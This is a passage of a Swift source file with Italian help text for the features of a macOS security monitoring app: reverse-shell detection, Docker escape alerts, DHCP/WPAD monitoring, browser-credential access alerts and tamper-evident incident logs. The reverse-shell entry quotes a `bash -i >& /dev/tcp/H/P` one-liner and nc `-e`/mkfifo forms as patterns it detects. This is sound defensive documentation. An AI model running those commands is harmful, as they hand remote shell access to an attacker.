                • Rotazione dei log: quando un log viene sostituito da un altro file, si accorcia, o viene svuotato sul posto e riscritto (copytruncate), il nuovo contenuto viene letto dall'inizio. Anche se dopo un copytruncate è tornato a superare la posizione precedente, un hash dei suoi primi 256 byte lo distingue.
                """,
                recommendation: "Controlla il log degli errori con `grep signal`, poi cerca nel log degli accessi, agli stessi orari, le richieste subito prima di ogni crash. Verifica anche se manca una correzione di sicurezza per nginx o Apache."
            ),
            LocalizedEntry(
                id: "feat_docker_event_guard",
                title: "Rileva container Docker privilegiati e mount di docker.sock (Pro, disattivata per impostazione predefinita)",
                summary: "Ti avvisa, all'avvio di un container, di configurazioni Docker rischiose che possono portare a un escape dal container, come container avviati con `--privileged` o con `/var/run/docker.sock` montato.",
                details: """
                • Come: ogni 20 secondi, `docker ps` trova solo i container appena avviati, e `docker inspect` ne verifica le impostazioni. Il formato di rilevamento è identico a quello dell'edizione Linux, così entrambe le piattaforme segnalano le stesse condizioni.
                • Solo notifica: si tratta di una configurazione rischiosa, non di una compromissione confermata (un agente di monitoraggio può essere eseguito privilegiato di proposito), quindi nulla viene bloccato automaticamente.
                • Disattivata per impostazione predefinita: la maggior parte degli utenti non usa Docker, quindi è disattivata anche in Pro.
                • Test: «⚠️ Simulazione di rilevamento rischi Docker (Modalità test)…» verifica il percorso di notifica senza toccare Docker.
                • Container di Exegol (ambiente di pentest): quando un container segnalato per modalità privilegiata o altro ha etichette `org.exegol.*` o usa un'immagine ufficiale di Exegol (`registry.exegol.com/exegol`, `nwodtuhs/exegol`), la notifica aggiunge una riga che lo indica. Essere un container di Exegol non basta mai da solo per notificare (molti lo avviano di proposito).
                • Cosa non vede: i container già in esecuzione all’attivazione non vengono ispezionati. Il controllo avviene ogni 20 secondi, quindi un container che parte e termina nel frattempo non viene visto. Finché docker non risponde (Docker Desktop fermo o non installato) non si rileva nulla e la voce di menu mostra ⚠️ e il motivo.
                """,
                recommendation: "Se usi Docker per lo sviluppo, attivala per individuare presto i rischi di escape dal container."
            ),
            LocalizedEntry(
                id: "feat_reverse_shell_watch",
                title: "Rilevamento di reverse shell in tempo reale (Pro)",
                summary: "Ogni pochi secondi controlla se ingresso e uscita di una shell o di un interprete dell'utente connesso sono una connessione TCP in uscita verso un server esterno e segnala una sospetta reverse shell. Solo Pro, attivo per impostazione predefinita.",
                details: """
                • Come aprirlo: attivi o disattivi con la voce della barra dei menu «🐚/✅ Sorveglia le reverse shell in continuo (Pro)».
                • Come funziona: ogni 4 secondi legge con libproc l'elenco dei processi e i descrittori di file aperti da ciascuno. Non esegue comandi esterni come lsof e non legge mai il contenuto della connessione. Se l'estensione di rete di RoamSwitch è installata, anche il processo che possiede una connessione TCP in uscita viene esaminato subito, appena l'estensione la vede. Il controllo ogni 4 secondi continua come prima, con o senza l'estensione.
                • Cosa rileva: (1) una shell o un interprete (sh, bash, zsh, python, perl, ruby, php, node e simili) il cui ingresso (fd 0) e la cui uscita (fd 1) sono la stessa connessione TCP in uscita stabilita (`bash -i >& /dev/tcp/H/P 0>&1`, o una riga Python che rileva un socket con dup2). (2) nc, ncat o socat che collegano un programma alla connessione con `-e`, `--exec` o `exec:`. (3) un nc accanto a una shell avviata dallo stesso processo padre, con ingresso e uscita su pipe (il ciclo con `mkfifo`; l'nc fornito con il Mac non ha `-e`, quindi si usa questa forma).
                • Quali controparti: per impostazione predefinita solo indirizzi pubblici. La LAN domestica, Tailscale (100.64.0.0/10) e i container non vengono sorvegliati, così lo sviluppo remoto e ProxyCommand non danno falsi allarmi. La voce di menu «Rilevamento reverse shell: includi i peer della rete locale» (oppure `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ReverseShellWatch.IncludePrivateV1 -bool true`) li aggiunge; il loopback non viene mai sorvegliato.
                • Cosa conta come in uscita: una connessione accettata su una porta in ascolto, o con porta locale inferiore a 49152, non è trattata come reverse shell.
                • Quando notifica: solo se vede lo stesso stato in due scansioni consecutive, una volta per processo. Lo stesso nome di programma verso la stessa controparte viene notificato al massimo una volta ogni 15 minuti.
                • Solo notifica: non termina mai il processo e non interrompe mai la rete da solo.
                • Limiti: l'app legge i processi dell'utente connesso e l'helper root legge quelli degli altri account, root compreso. Un helper più vecchio dell'app non viene interpellato, e allora un processo di root non si vede. Non vengono sorvegliati i programmi con un nome fuori dall'elenco, né le connessioni verso indirizzi privati finché quella voce di menu è disattivata. Una reverse shell scritta solo in un file di script non si vede finché non si collega.
                • Elenco consentiti: per un programma che riconosce, usi «Aggiungi l'ultimo rilevamento di reverse shell all'elenco consentiti…» per aggiungerlo come «nome@destinazione».
                • La regola `exec.reverse_shell_argv` del registratore di esecuzione dei processi (feat_exec_recorder) rileva all'avvio la forma scritta in una riga di comando. Questa funzione rileva lo stato reale dopo la connessione.
                • Viene disattivata automaticamente se si perde la licenza Pro.
                """,
                recommendation: "Quando arriva la notifica, controlli il percorso del programma e il suo processo padre. Se non lo riconosce, termini il processo e scolleghi la rete prima di indagare."
            ),
            LocalizedEntry(
                id: "feat_network_settings_watch",
                title: "Monitoraggio delle modifiche alle impostazioni di rete (DHCP falso e WPAD, Pro)",
                summary: "Confronta i server DNS, il router e la configurazione automatica del proxy (PAC) distribuiti dalla rete connessa con quanto la stessa rete aveva dato in precedenza e segnala le differenze. È un indizio di un server DHCP falso o di un attacco man-in-the-middle tramite WPAD. Solo Pro, attivo per impostazione predefinita.",
                details: """
                • Come aprirlo: attivi o disattivi con la voce della barra dei menu «🌐/✅ Sorveglia le modifiche alle impostazioni di rete (Pro)».
                • Come funziona: riceve le modifiche dall'archivio di configurazione di sistema di macOS (SCDynamicStore), attende alcuni secondi e legge DNS e router delle interfacce cablata e Wi-Fi (en). Non usa comandi esterni né traffico di rete.
                • Con cosa confronta: una rete si distingue dal nome Wi-Fi (SSID) oppure, se il nome non è leggibile e per le reti cablate, dall'indirizzo hardware del router. Una rete vista per la prima volta viene solo memorizzata, senza notifica.
                • Modifiche notificate: (1) un server DNS mai visto su quella rete (esclusi l'indirizzo del router stesso, i resolver pubblici noti e il DNS sicuro di RoamSwitch). (2) un router mai visto e un server DNS mai visto che compaiono insieme, che è ciò che distribuisce un server DHCP falso e la notifica consiglia di smettere di usare la rete se non riconosci la modifica. (3) una configurazione automatica del proxy (PAC) da un host mai visto. (4) il «rilevamento automatico del proxy» (WPAD) appena attivato. Se il router stesso è nuovo e distribuisce anche il proprio indirizzo come server DNS, compare la stessa notifica (router nuovo più server DNS nuovo); l'indirizzo del router è escluso solo quando il router è già noto.
                • Cosa ignora: un router che cambia da solo viene solo ricordato (la sostituzione è comune, e le modifiche al gateway sono coperte dalla cronologia delle reti e dal monitoraggio ARP). VPN, Tailscale e altri tunnel (utun ecc.) non vengono letti. Il DNS salvato nelle impostazioni di un servizio (da lei, da un profilo di configurazione o dal DNS sicuro di RoamSwitch) non proviene dalla rete e non viene confrontato con la cronologia della rete (lo tratta il punto seguente). Un profilo DNS-over-HTTPS non compare qui. In una rete che ha mostrato tre o più router (campus o ufficio con una sottorete per sede), un nuovo router è considerato normale.
                • DNS salvato: un server DNS nuovo nelle impostazioni salvate di un servizio cablato o Wi-Fi (scritto da `networksetup -setdnsservers` o dal pannello Rete di Impostazioni di Sistema) viene segnalato una volta, come avviso debole. Sono esclusi l'indirizzo del router stesso, il loopback, i resolver pubblici noti, il DNS sicuro di RoamSwitch e tutto ciò che quel servizio aveva già salvato. Non si può sapere chi abbia scritto l'impostazione salvata, quindi una modifica fatta da te appare uguale; accettala dal menu per registrarla come nota. La prima lettura dopo l'avvio del controllo e un servizio visto per la prima volta vengono solo appresi. I servizi dei tunnel (utun e simili) non vengono letti.
                • Accettare: la stessa notifica viene inviata una sola volta. Per una modifica di cui conosce il motivo, come la sostituzione del router, scelga nel menu «Aggiorna il riferimento delle impostazioni di rete allo stato attuale…» per registrare lo stato presente come quello proprio di quella rete. Non accetta mai da solo.
                • Rapporto con la verifica: la voce di verifica «Rilevamento automatico del proxy (WPAD / PAC)» (proxy_autodiscovery) controlla se WPAD o un PAC fornito dalla rete è in vigore in questo momento.
                • Solo notifica: non modifica alcuna impostazione e non blocca nulla.
                • Limiti: un server DHCP falso in sé non si vede; solo la differenza nel suo risultato è un indizio. Un server falso che distribuisce gli stessi DNS e router di prima non viene trovato. macOS non ha LLMNR. Il servizio di nomi NetBIOS (netbiosd) esiste su macOS, ma la manomissione delle sue risposte non è monitorata. mDNS (Bonjour) è una funzione che opera come previsto e non è trattata come rilievo.
                • Viene disattivato automaticamente se si perde la licenza Pro.
                """,
                recommendation: "Quando arriva la notifica, controlli il nome della rete e i server DNS o il router indicati. Se ha cambiato router o provider, accetti; se non lo riconosce, smetta di usare quella rete."
            ),
            LocalizedEntry(
                id: "feat_browser_credential_watch",
                title: "Monitoraggio dell'accesso alle credenziali del browser (Pro, disattivato di default)",
                summary: "Avvisa quando un programma diverso dal browser legge il file in cui un browser conserva le password o i cookie salvati. Solo Pro, disattivato di default, solo avviso. I programmi che riconosce, come uno di backup, si possono escludere.",
                details: """
                • Come aprirlo: voce di menu «Monitoraggio dell'accesso alle credenziali del browser (Pro)». È disattivato di default, anche con Pro. Sa chi ha aperto il file dall'estensione Endpoint Security; senza l'estensione osserva da sé i file e cerca il programma in un secondo momento con lsof, e può non riuscire a indicare il programma.
                • Che cosa osserva: i file di password e cookie salvati di Chrome, Brave, Edge, Vivaldi, Chromium, Arc, Opera e Opera GX (Login Data, Cookies), di Firefox (logins.json, key4.db, cookies.sqlite) e Cookies.binarycookies di Safari solo quando macOS lascia a RoamSwitch la lettura di quella cartella. La lettura da parte del browser stesso non viene segnalata.
                • L'avviso: indica l'archivio, il programma (percorso completo e PID), il suo processo padre e il suo comando. La lettura da parte di un programma sconosciuto può essere malware che ruba credenziali (MITRE T1539). Solo avviso: la rete non viene mai interrotta.
                • Eccezioni (Pro): un programma di backup come rsync, restic o Carbon Copy Cloner legge questi file per progetto. Usi il pulsante dell'avviso, oppure digiti una voce nell'elemento di menu «Notifiche sulle credenziali del browser interrotte…». Una voce è un ID team di firma (tutti i programmi di quello sviluppatore; la firma deve essere valida) o un percorso di programma (esattamente quel percorso; vale anche per un altro file messo più tardi nello stesso percorso, perché un percorso non porta una firma). Una voce non scade; l'elenco contiene fino a 64 voci e i pulsanti degli avvisi si possono usare 20 volte al giorno. «Riprendi tutte le notifiche interrotte» nella finestra svuota l'elenco.
                • Nessun pulsante per gli strumenti generici: l'avviso su una shell, un interprete o uno strumento di rete come sh, python o curl non ha pulsante, perché escluderlo nasconderebbe ogni script eseguito tramite esso. Una voce simile si aggiunge solo digitandola nella finestra.
                • Che cosa fa un accesso escluso: nessun banner e nessuna voce nella cronologia degli avvisi. Viene registrato come informazione («escluso dalla persona») nel registro delle attività di sicurezza (`get_incident_timeline`, source browserCredentialWatch) e non compare in `recentEvents` di `get_browser_credential_watch_status`. Il monitoraggio resta attivo e conta come attivo.
                • MCP: la voce `browserCredentialWatchGuard` di `get_guard_status` contiene `userExclusionCount` e `userExclusions` (kind, value, developerName, addedAt, source), in sola lettura. Tramite MCP non si può aggiungere nessuna eccezione. `source` indica come è stata aggiunta la voce (un pulsante della notifica o inserimento manuale); le voci salvate da una versione precedente non lo hanno.
                """,
                recommendation: "Se il programma non lo ha configurato lei, tratti l'avviso come reale: scopra da dove viene il programma, lo termini e cambi le password salvate in quel browser. Escluda solo i programmi che ha installato di proposito, come uno strumento di backup."
            ),
        ]
    }

    // MARK: - Features: audit, monitoring & platform

    private static func featuresItAudit() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_critical_path_fim",
                title: "Monitoraggio manomissione dei file di sistema critici (Critical Path FIM) (Pro)",
                summary: "Registra una base di riferimento SHA-256 di file critici come sudoers, la configurazione SSH, PAM e hosts, che gli aggiornamenti legittimi del sistema o le installazioni di app quasi mai modificano, e ti avvisa di qualsiasi modifica, eliminazione o nuovo file.",
                details: """
                • File: `/etc/sudoers`, tutto ciò che si trova sotto `/etc/sudoers.d/`, tutto ciò che si trova sotto `/etc/pam.d/`, `/etc/ssh/sshd_config`, tutto ciò che si trova sotto `/etc/ssh/sshd_config.d/`, `/etc/hosts`, e `~/.ssh/authorized_keys` di root. Sono accessibili solo a root, quindi l'helper privilegiato calcola gli hash.
                • Quando: gli FSEvents su `/etc`, `/etc/pam.d` e `/etc/ssh` attivano una nuova scansione quasi in tempo reale, con una scansione oraria come rete di sicurezza.
                • Base di riferimento: catturata alla prima scansione. Una modifica o un'eliminazione rilevata non viene mai adottata automaticamente come nuova base, quindi il rilevamento resta finché una persona non lo esamina; lo stesso stato non viene rinotificato, ogni modifica successiva sì. Un file nuovo o eliminato sotto `/etc/ssh/sshd_config.d/` viene notificato una volta e poi recepito nella base. sudoers, sudoers.d, PAM (`/etc/pam.d/`) e authorized_keys di root sono rilevamenti protetti: lì nulla viene acquisito automaticamente, nemmeno file nuovi o eliminati, e né il filtro delle notifiche ripetute né una finestra di manutenzione trattengono i loro avvisi (feat_automation_safety). `/etc/pam.d/sudo_local`, creato quando si attiva Touch ID per sudo, viene notificato una volta e resta un rilevamento finché non viene accettato. Quando un file PAM cambia dopo un aggiornamento di macOS, l'avviso lo dice. Per accettarle: «Protezione malware» → «Aggiorna il riferimento dei file critici allo stato attuale…», che prima elenca le differenze.
                • Avviso di punto cieco: se l'helper non è raggiungibile per 3 scansioni consecutive, ti viene segnalato che il rilevamento delle manomissioni non funziona.
                • Nota: mentre la Protezione link funziona con il ripiego su hosts, RoamSwitch stesso può riscrivere la sua sezione gestita di `/etc/hosts`. I LaunchAgent / Daemon sono coperti da feat_persistence_monitor_guard.
                • Predefinito: si attiva automaticamente alla prima attivazione di Pro. Menu: «Protezione malware» → «Monitora periodicamente i file di sistema critici per rilevare manomissioni (Pro)».
                • Indizio SSH: la notifica aggiunge le sessioni SSH aperte nello stesso periodo (da 30 minuti prima della modifica): sorgente, account, metodo di autenticazione e se la sessione è ancora aperta. È solo un indizio basato sulla sovrapposizione degli orari e non indica se quella sessione ha modificato il file (questo Mac non registra quale processo ha scritto). Se non è stato trovato alcun accesso SSH, lo segnala.
                """,
                recommendation: "Quando ricevi un avviso, verifica se hai effettuato tu stesso la modifica (ad esempio `sudo visudo` o una modifica di configurazione). In caso contrario, esamina subito il file e valuta di cambiare la password."
            ),
            LocalizedEntry(
                id: "feat_security_log_audit",
                title: "Audit registro di sicurezza Mac (manuale, rilevamento anomalie modello, copia per consulenza IA)",
                summary: "Estrae dal registro unificato di macOS i fallimenti sudo, le connessioni SSH, i blocchi Gatekeeper, i rilevamenti XProtect e gli eventi di autenticazione, ed elenca anche nuovi pattern di log e picchi di frequenza (anomalie di modello). Disponibile nell'edizione gratuita.",
                details: """
                • Apri: «Audit sicurezza Mac» → «📜 Audit registro di sicurezza Mac…», oppure lo strumento MCP `audit_security_logs`.
                • Periodo: ultime 24 ore, 3 giorni o 7 giorni.
                • Schede riepilogative: fallimenti Sudo, connessioni SSH, blocchi Gatekeeper, rilevamenti XProtect, anomalie di modello. Filtrabile per categoria e ricercabile.
                • Anomalie di modello: le righe di log vengono trasformate in modelli mascherando le parti variabili (indirizzi IP, indirizzi esadecimali, numeri). Fa emergere pattern mai visti su questo Mac ([nuovo]) e picchi ben oltre la loro frequenza abituale ([picco z=…], punteggio z pari o superiore a 3). La frequenza di ogni pattern viene appresa dopo 3 osservazioni, dopodiché un volume normale non allerta più.
                • Verdetto in linguaggio semplice: un assistente basato su regole sul dispositivo riassume il risultato per i non esperti con punti specifici da verificare (nessuna API esterna).
                • Output: «Copia rapporto», «Copia materiali per consulenza IA» (copia una domanda più i log da incollare in Claude, ChatGPT e simili; RoamSwitch non invia nulla), e «Esporta CSV (Pro)».
                """,
                recommendation: "Eseguila quando continuano ad arrivare notifiche sospette o il Mac si comporta in modo strano, e verifica se ci sono rilevamenti XProtect o un aumento dei fallimenti sudo."
            ),
            LocalizedEntry(
                id: "feat_scheduled_log_audit",
                title: "Controllo periodico dei log (Pro)",
                summary: "Esegue l'audit dei log in background ogni ora. Notifica solo le righe di cui tipo e azione sono chiari, come errori di autenticazione e modifiche ai permessi. Le anomalie statistiche di cui non si può stabilire il tipo non vengono notificate; sono registrate nella cronologia notifiche.",
                details: """
                • Pianificazione: ogni ora, analizzando l'ultima ora. La prima scansione parte circa 10 secondi dopo l'attivazione; poiché include i log di avvio dell'app stessa, quella esecuzione apprende soltanto e non notifica.
                • Tipi notificati: rifiuti di sudo (password errata e simili), accessi SSH non riusciti e riusciti, autenticazioni dell'amministratore non riuscite, reimpostazioni dei permessi di privacy, blocchi di Gatekeeper, avvisi del kernel (panic, watchdog), errori del disco e del file system e arresti anomali ripetuti di un'app (3 o più volte in un'analisi). La gravità è fissa per tipo e non dipende dalla dimensione di una statistica.
                • Notifica: la conclusione, cosa fare e la causa, poi il programma e la sua firma, la prima comparsa, la frequenza passata di quel tipo e il comando `log show` che mostra le righe.
                • Solo nella cronologia notifiche: le esecuzioni con diritti di amministratore (ad esempio un'autenticazione dell'amministratore riuscita). I nuovi schemi e i picchi di frequenza di cui non si può stabilire il tipo sono registrati come un solo elemento, «Audit dei registri: nuovi schemi non classificati: N», senza notifica.
                • Condiviso con l'audit manuale: usa la stessa analisi e la stessa base appresa dell'«Audit registro di sicurezza Mac» manuale e dello strumento MCP `audit_security_logs`. Mentre il controllo periodico dei log è in funzione (attivato e con Pro attivo), un audit tramite MCP si limita a esaminare e rispondere: non modifica né la base appresa né la cronologia notifiche, quindi il controllo periodico successivo segnala comunque ciò che MCP ha trovato per primo.
                • Predefinito: si attiva automaticamente alla prima attivazione di Pro. Menu: «Protezione malware» → «Controllo periodico dei log (Pro)».
                """,
                recommendation: "Quando arriva una notifica, incolla in Terminale il comando della riga «Verifica» per vedere le righe. Se era una tua azione (il tuo sudo, il tuo errore di accesso), non serve fare nulla."
            ),
            LocalizedEntry(
                id: "feat_containment_incident_timeline",
                title: "Cronologia degli incidenti di contenimento (registro unificato, corrispondenza MITRE ATT&CK)",
                summary: "Salva le quattro risposte automatiche (spoofing ARP, file esca ransomware, interruzione collegata a XProtect, blocco automatico di porta sconosciuta) in un unico registro cronologico sul dispositivo, così puoi rivedere in seguito cosa è successo, cosa è stato fatto e quando è stato risolto.",
                details: """
                • Registrato: ora, origine, gravità, riepilogo, nome del processo e PID (se noto), azione intrapresa, e ora e motivo della risoluzione (rilasciato manualmente, rilasciato automaticamente per timeout, o aggiunto alla lista consentiti).
                • MITRE ATT&CK: un identificatore di tecnica viene aggiunto solo quando la corrispondenza è certa (spoofing ARP = T1557; file esca eliminato o rinominato = T1485; cifratura = T1486; altra manomissione = T1565). Nulla viene indovinato.
                • Archiviazione: `~/Library/Application Support/RoamSwitch/containment_incident_timeline.json` (i 200 più recenti). Non viene mai inviato da nessuna parte.
                • Lo strumento MCP `get_incident_timeline` restituisce questa cronologia unificata (utile per il triage con un'IA locale durante un Air-Gap). La cronologia per singola protezione è disponibile anche tramite `get_canary_status`, `get_port_anomaly_incidents` e `get_runtime_threat_status`.
                • Quando viene salvato un pacchetto di prove, il salvataggio si aggiunge come record sotto quello del rilevamento, e il record del rilevamento riceve il nome del pacchetto e lo SHA-256 del suo manifest. Il collegamento si crea solo se è noto l'id del record che lo ha originato, mai per la sola vicinanza nel tempo. `get_incident_timeline` aggiunge parentEventID, rootEventID ed evidenceRefs solo dove esistono. `get_incident_timeline` controlla inoltre ogni pacchetto indicato da evidenceRefs rispetto alla catena di ancoraggio così com'è ora e restituisce il risultato in evidenceChecks (matches, bundle_missing, manifest_altered, ref_changed, chain_broken, not_anchored, unchecked); stale è true quando il riferimento non corrisponde più alla catena.
                • Quando il file dei registri non è leggibile (danneggiato o senza permesso), viene indicato come illeggibile invece di un elenco vuoto (finestra del registro attività; recordFile è unreadable in `get_incident_timeline`). Un file danneggiato viene messo da parte come .bak prima della scrittura del prossimo record (non viene né sovrascritto né eliminato).
                • Catena dei record: ogni record contiene l'hash del precedente (prevHash, SHA-256). Se una parte dei record è stata modificata o rimossa e la catena non torna, la finestra del registro attività mostra un banner, e `get_incident_timeline` lo segnala in chain e chainBreak. È solo un avviso: tutti i record leggibili restano visibili. Non c'è una chiave, quindi una riscrittura dell'intero file non viene distinta.
                • Input perso: quando l'input della protezione che ha creato un record si è perso tra 5 minuti prima e 1 minuto dopo (o è perso ora), il record riceve blindNear, e il registro attività indica che eventi correlati potrebbero essere sfuggiti.
                • Raggruppamento: oltre ai processi collegati alla stessa causa dal programma che li ha avviati e allo stesso processo, gli incidents di `get_incident_timeline` raggruppano anche i record sullo stesso indirizzo remoto (origine SSH, origine di una scansione delle porte, controparte di una reverse shell; entro 60 minuti) e quelli della stessa sessione SSH (sshSession). Il raggruppamento è una stima automatica, non la prova di un unico attacco.
                """,
                recommendation: "Dopo un'interruzione automatica, esamina questa cronologia insieme alla cronologia notifiche per trovare la causa ed evitare che si ripeta."
            ),
            LocalizedEntry(
                id: "feat_automation_safety",
                title: "Rilevamenti protetti, finestra di manutenzione, e registro e limiti delle risposte automatiche",
                summary: "I rilevamenti che richiedono sempre una persona (rilevamenti protetti) sono definiti in un solo punto, e i loro avvisi non vengono mai trattenuti. Ogni blocco, sospensione e isolamento automatico viene registrato e confermato sullo stato reale; ciò che supera l'ambito impostato delle risposte automatiche resta solo una raccomandazione.",
                details: """
                • Rilevamenti protetti: la lettura di una credenziale esca (honeytoken) e le modifiche a sudoers e sudoers.d, PAM (`/etc/pam.d/`) e authorized_keys di root. Non sono soggetti al filtro delle notifiche ripetute, alla finestra di manutenzione né ad alcuna acquisizione automatica in una base. Nemmeno una modifica PAM dopo un aggiornamento di macOS viene acquisita automaticamente; l'avviso dice che è stata trovata dopo l'aggiornamento. Solo «Aggiorna il riferimento dei file critici allo stato attuale…» li acquisisce nella base.
                • Finestra di manutenzione: menu → «Ripristino e disinstallazione» → «Avvia una finestra di manutenzione…». Scegli 1, 2 o 4 ore; il motivo è obbligatorio. Serve la password di un amministratore, e l'helper privilegiato la salva con i permessi di root. Durante la finestra, le notifiche diverse dai rilevamenti protetti restano nella cronologia notifiche senza banner né suono, e alla fine viene mostrato una volta un riepilogo. Il rilevamento e le risposte automatiche continuano.
                • Registro delle risposte automatiche: il blocco di un'origine SSH, il blocco di un'origine di scansione delle porte, l'Air-Gap, la sospensione di un processo e il blocco di un account del server web vengono registrati dall'helper privilegiato prima e dopo l'esecuzione (`/Library/Application Support/RoamSwitch/action_journal.jsonl`, leggibile e scrivibile solo da root). Dopo ognuna si rileggono le regole pf (`pfctl -sr`) o lo stato del processo, e viene segnata come fatta solo se è in effetto. Se l'helper si è riavviato a metà, il registro viene chiuso all'avvio in base allo stato reale. I file in quarantena li registra l'app nel proprio registro.
                • Ripristino di emergenza della rete: prima si annullano, dalla più recente alla più vecchia, le risposte di rete registrate (Air-Gap, blocchi di origini SSH, blocchi di origini di scansione); poi si ripristinano le voci consuete. I processi sospesi e gli account bloccati si rilasciano dalle rispettive schermate.
                • Limiti delle risposte automatiche: menu → «Ripristino e disinstallazione» → «Limiti delle risposte automatiche…». Imposta fin dove possono arrivare le risposte automatiche (niente / fino al blocco di un'origine / fino alla sospensione di un processo / fino all'Air-Gap). Ciò che va oltre non viene eseguito e viene notificato «Una risposta automatica è diventata una raccomandazione» (una volta all'ora per tipo). Le risposte fatte a mano non sono limitate. Modificarli richiede la password di un amministratore.
                • Nulla di tutto ciò si può cambiare da un agente IA (MCP).
                """,
                recommendation: "Se sai che lavori o un aggiornamento provocheranno molte notifiche, usa una finestra di manutenzione e poi controlla il riepilogo e la cronologia notifiche."
            ),
            LocalizedEntry(
                id: "feat_forensic_evidence_bundles",
                title: "Pacchetti di prove degli incidenti e rilevamento delle manomissioni",
                summary: "I pacchetti di prove salvati automaticamente quando si contiene un ransomware o una minaccia in esecuzione vengono controllati poi, con un registro a catena tenuto fuori dai pacchetti, per vedere se sono stati alterati. È rilevamento delle manomissioni, non prevenzione.",
                details: """
                • Salvataggio: quando si contiene un ransomware o una minaccia in esecuzione, l'elenco dei processi, le connessioni di rete, i file modificati di recente nelle cartelle sorvegliate e (se identificato) i file aperti dal processo sospetto vengono salvati come pacchetto in `~/Library/Application Support/RoamSwitch/incident-evidence/`. manifest.json contiene lo SHA-256 di ogni file. Non sono inclusi una cattura dei pacchetti e la memoria del processo. Vengono salvati anche indirizzi, porte e stati dei socket TCP e UDP del processo sospetto (`process/network.json`; non ciò che è stato inviato). Eccezione: se attivi la «Pre-acquisizione dei pacchetti» facoltativa (disattivata per impostazione predefinita, Pro), viene salvato il traffico degli ultimi secondi con ogni pacchetto tagliato alla fine delle sue intestazioni (senza contenuto; `packet_preroll/`, con lo SHA-256 di ogni file). L'acquisizione stessa scrive i primi 96 byte di ogni pacchetto (le intestazioni e, se sono brevi, un po' del contenuto) in una cartella leggibile solo da root, solo per un breve periodo recente.
                • Collegamento: manifest.json riporta l'id del record di rilevamento che ha avviato il salvataggio (solo se noto). Nella cronologia degli incidenti il record di rilevamento rimanda al pacchetto per nome.
                • Catena: lo SHA-256 del manifest del pacchetto viene scritto, una riga alla volta e insieme all'hash della riga precedente, in `chain.log` fuori dal pacchetto (nella stessa cartella incident-evidence, 0600). Una scrittura viene confermata solo dopo essere stata scaricata su disco (F_FULLFSYNC).
                • Verifica: lo strumento MCP di sola lettura `get_forensic_evidence_bundles` restituisce un valore `integrity` per ogni pacchetto: `verified`, `manifest_altered`, `artifact_altered:<nome>`, `artifact_missing:<nome>`, `not_anchored` (un pacchetto creato prima della catena, o la cui riga è stata rimossa) o `chain_broken` (la catena è interrotta e la sua parte leggibile non contiene alcuna riga per questo pacchetto, che quindi non si può verificare). Restituisce anche `chainOk` e `chainBrokenAt` per tutta la catena e `missingBundles` per i pacchetti che la catena elenca e che sono spariti.
                • Marca iniziale e testa della catena: un nuovo registro inizia con una marca iniziale (una riga per il pacchetto `@genesis`). In un registro che ce l'ha, un pacchetto acquisito dopo la marca ma senza riga è `anchor_removed` (la sua riga è stata tagliata dalla fine); un pacchetto precedente alla marca resta `not_anchored`. `get_forensic_evidence_bundles` e `get_incident_timeline` restituiscono anche `chainHead` (`seq` è il numero di righe, `chain` l'hash dell'ultima). Conservalo fuori da questo Mac e passalo di nuovo più tardi come `witness` (`SEQ:HASH`): `chainWitness` sarà allora `consistent`, `truncated` (meno righe di prima), `diverged` (l'hash di quella riga differisce), `invalid` o `chain_broken`. La testa di ogni nuova riga viene scritta anche nel registro di sistema (tag `roamswitch-evidence`). Ogni manifest riporta quanto è durata l'acquisizione (`durationMs`) e quando è stato completato ogni artefatto (`elapsedMs`).
                • Quando la catena non è più continua: a quel registro non viene aggiunta alcuna riga, per non nascondere dove si è interrotta. Viene conservato con un nome che inizia con `chain-broken-`, si inizia un nuovo registro e ricevi una sola notifica. Il nuovo registro inizia con il nome e lo SHA-256 del registro conservato. I registri conservati non vengono mai eliminati. La causa è una modifica del registro oppure un difetto delle versioni precedenti, che potevano salvare due pacchetti contemporaneamente. `get_forensic_evidence_bundles` e `get_incident_timeline` elencano i registri conservati in `earlierBrokenLogs` (`chainOk` riguarda solo il registro in uso). Un pacchetto salvato dopo il punto in cui un registro conservato si è interrotto compare come `chain_broken`. Se i registri conservati sono troppi, non ne viene iniziato uno nuovo: spostali in un'altra cartella come indicato nella notifica.
                • Limite: è rilevamento delle manomissioni, non prevenzione. Chi può riscrivere sia la cartella sia il log può costruire una cronologia coerente.
                """,
                recommendation: "Prima di fare affidamento su un pacchetto il cui `integrity` non è `verified`, controlla se la cartella è stata modificata. `not_anchored` compare anche per i pacchetti creati prima della catena."
            ),
            LocalizedEntry(
                id: "feat_security_activity_log",
                title: "Registro attività di sicurezza (ricerca, filtri e un grafico temporale su tutti gli incidenti)",
                summary: "Unisce la cronologia degli incidenti di contenimento e le rilevazioni di malware confermate negli allegati e-mail in un'unica schermata, ricercabile per parola chiave, filtrabile per categoria/gravità ed esplorabile tramite un grafico temporale.",
                details: """
                • Per aprirla: menu «Audit sicurezza Mac» → «📈 Registro attività di sicurezza…».
                • Origini dati: la cronologia degli incidenti di contenimento (feat_containment_incident_timeline, i 200 più recenti) unita alle rilevazioni di malware confermate dalla protezione dei download webmail (feat_webmail_download_guard).
                • Filtri: categoria (spoofing ARP, file esca ransomware, Air-Gap collegato a XProtect, anomalia di porta, ClickFix, registrazione dell'esecuzione, rilevamento entropia ransomware, honeytoken, monitoraggio credenziali browser, rilevamento reverse shell, monitoraggio delle impostazioni di rete, download pericoloso), gravità (tutte/info/warning/critical), periodo (ultime 24 ore / ultimi 3 giorni / ultimi 7 giorni / tutto il periodo), e ricerca in testo libero (corrispondenza di sottostringa senza distinzione tra maiuscole/minuscole su riepilogo, dettaglio e nome categoria).
                • Grafico temporale: istogramma del numero di rilevazioni nel periodo selezionato — barre orarie per una finestra di 72 ore o meno, giornaliere oltre tale soglia, con passaggio automatico. Fai clic su una barra per limitare l'elenco a quella fascia oraria; fai di nuovo clic per rimuovere il filtro.
                • Limite di visualizzazione: mostra fino alle 500 voci più recenti (un messaggio avvisa se ce ne sono altre e suggerisce di affinare i filtri).
                • Esportazione: esportazione CSV (Pro). Nelle esportazioni CSV (cronologia notifiche, audit dei log, registro delle attività, scansioni CVE e simili), una cella che inizia con =, +, -, @, una tabulazione o un ritorno a capo riceve un ' davanti, così che un foglio di calcolo non la esegua come formula (anche un pacchetto npm @scope/pkg riceve il ').
                • Differenza rispetto a schermate simili: «Audit registro di sicurezza Mac» copre un'altra origine dati, il registro unificato di macOS stesso (sudo, SSH, Gatekeeper, XProtect). «Cronologia notifiche» è il registro di 7 giorni di ogni notifica inviata da RoamSwitch. Questa schermata è l'unico posto per cercare tra le decisioni di contenimento prese direttamente da RoamSwitch.
                """,
